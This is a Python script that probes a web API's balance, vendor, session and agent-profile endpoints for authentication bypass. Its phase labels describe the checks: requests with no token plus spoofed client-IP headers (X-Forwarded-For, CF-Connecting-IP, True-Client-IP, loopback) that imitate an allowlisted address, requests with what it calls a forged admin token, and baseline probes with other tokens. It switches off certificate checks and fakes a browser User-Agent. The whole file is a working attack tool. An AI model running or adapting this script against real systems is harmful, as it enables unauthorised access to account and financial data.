import os, json, ssl, urllib.request, urllib.error
BASE=os.environ['BASE'].rstrip('/')
TOKENS={'admin':os.environ.get('TOK_ADMIN',''),'landing':os.environ.get('TOK_LANDING',''),'rand':os.environ.get('TOK_RAND',''),'bad':os.environ.get('TOK_BAD','')}
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36'
EPTS=['/','/api/v2/status','/api/v1/status','/api/v2/agent/balance','/api/v2/vendors/list','/api/v2/evosession/list','/api/v2/vendor/balance','/api/v2/agent/settings','/api/v2/agent/profile','/api/v2/games/list']
IP='166.88.95.11'
HVAR={
 'none':{},
 'xff':{'X-Forwarded-For':IP},
 'cfip':{'CF-Connecting-IP':IP},
 'xffcf':{'X-Forwarded-For':IP,'CF-Connecting-IP':IP},
 'xclient':{'X-Client-IP':IP},
 'trueclient':{'True-Client-IP':IP},
 'forwarded':{'Forwarded':'for='+IP},
 'xfflo':{'X-Forwarded-For':'127.0.0.1'},
}
def req(path, tok, hv):
    h={'User-Agent':UA,'Accept':'application/json, text/javascript, */*'}
    if tok: h['Authorization']='Bearer '+tok
    h.update(hv)
    r=urllib.request.Request(BASE+path,headers=h,method='GET')
    try:
        with urllib.request.urlopen(r,timeout=25,context=ctx) as resp:
            body=resp.read(4000); st=resp.status; hd=resp.headers
    except urllib.error.HTTPError as e:
        try: body=e.read(4000)
        except Exception: body=b''
        st=e.code; hd=e.headers
    except Exception as e:
        return {'status':'ERR','err':repr(e)[:120]}
    return {'status':st,'len':len(body),'wwwa':hd.get('WWW-Authenticate'),'rc':hd.get('Request-Context'),'srv':hd.get('Server'),'body':body[:180].decode('utf-8','replace')}
print('### PHASE1 no-token, real azure egress + spoofed header variants')
for ept in EPTS:
    for hn,hv in HVAR.items():
        print(json.dumps({'ph':1,'ept':ept,'tok':'none','hdr':hn,**req(ept,'',hv)}))
print('### PHASE2 forged-admin token')
for ept in ['/api/v2/agent/balance','/api/v2/vendors/list','/api/v2/vendor/balance','/api/v2/agent/profile','/api/v2/evosession/list']:
    for hn,hv in HVAR.items():
        print(json.dumps({'ph':2,'ept':ept,'tok':'admin','hdr':hn,**req(ept,TOKENS['admin'],hv)}))
print('### PHASE3 landing/bad/rand baseline')
for tn in ['landing','bad','rand']:
    for ept in ['/api/v2/agent/balance','/api/v2/vendors/list']:
        for hn in ['none','xff','xffcf']:
            print(json.dumps({'ph':3,'ept':ept,'tok':tn,'hdr':hn,**req(ept,TOKENS[tn],HVAR[hn])}))
print('DONE')
